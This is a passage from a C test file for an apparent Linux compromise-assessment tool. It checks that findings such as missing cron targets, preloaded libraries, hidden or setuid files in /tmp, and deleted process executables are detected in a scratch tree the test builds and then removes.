		const struct kof_ca_file *x = kof_ca_row(m, KOF_CA_E_FILE, i);

		links += (x->flags & KOF_CA_FF_LINK) != 0;
	}
	ok(links == 2, "both links are rows, flagged LINK, not entered");
	snprintf(full, sizeof full, "%s/etc/cron.d/locked", FS);
	(void)chmod(full, 0644);
	kof_ca_model_free(m);
}

static void case_pipeline(struct kof_ca_model *m, struct kofa_ca_req *rq)
{
	struct kof_ca_resolve_req rr;
	struct kof_ca_resolve_res rres;
	struct kof_ca_assess_req aq;
	struct kof_ca_assess_res ares;
	const struct kof_ca_persist *p;

	printf("\nresolve and assess on the tree:\n");
	memset(&rr, 0, sizeof rr);
	rr.m = m;
	rr.plat = kof_ca_platform_native();
	rr.roots = rq->roots;
	ok(kof_ca_resolve(&rr, &rres) == 0 && rres.persist_target > 10, "resolve: startup targets joined");
	p = row_with(m, "kofa_ca_st_cron", "/usr/local/bin/job --x");
	ok(p && !strcmp(p->target, "/usr/local/bin/job") && p->target_file != KOF_CA_NONE &&
	   !(((const struct kof_ca_file *)kof_ca_row(m, KOF_CA_E_FILE, p->target_file))->flags & KOF_CA_FF_EXISTS),
	   "a cron command's program, read and found missing");
	aq.m = m;
	ok(kof_ca_assess(&aq, &ares) == 0 && ares.findings > 0, "assess: findings");
	ok(findings(m, "P-12") == 1, "P-12 from the pid probe's row");
	ok(findings(m, "K-1") == 1 && findings(m, "K-2") == 1, "K-1 (ghost) and K-2 (OE)");
	ok(findings(m, "S-8") == 2, "S-8: the two preloaded libraries");
	ok(findings(m, "S-1") >= 1, "S-1: a startup entry points at a missing file");
	ok(findings(m, "A-H1") >= 1, "A-H1: /tmp/.hid");
	ok(findings(m, "F-5") >= 1, "F-5: /tmp/suid");
	ok(findings(m, "P-1") == 2, "P-1: the deleted executable of pid 10 (two rows were made of it)");
}

int main(void)
{
	struct kof_ca_model *m;
	struct kofa_ca_req rq;

	snprintf(R, sizeof R, "build/kof_ca_lx_XXXXXX");
	if (!mkdtemp(R)) {
		printf("ca_lx: no scratch directory\n");
		return 2;
	}
	snprintf(FS, sizeof FS, "%s/fs", R);
	snprintf(PR, sizeof PR, "%s/proc", R);
	snprintf(SY, sizeof SY, "%s/sys", R);
	build_tree();
	build_startup();
	m = kof_ca_model_new(NULL, NULL);
	m->budget.max_pid = 30;
	rq.m = m;
	rq.roots.fs = FS;
	rq.roots.proc = PR;
	rq.roots.sys = SY;
	case_system(&rq);
	case_proc(&rq);
	case_startup(&rq);
	case_files(&rq);
	case_pipeline(m, &rq);
	case_hostile(&rq);
	kof_ca_model_free(m);
	{
		char cmd[400];

		/* The scratch tree is the test's own, under build/. */
		snprintf(cmd, sizeof cmd, "rm -r -- '%s'", R);
		if (system(cmd) != 0)
			printf("ca_lx: %s left behind\n", R);
	}
	printf("\nca_lx: %d/%d checks passed\n", checks - fails, checks);
	return fails ? 1 : 0;
}
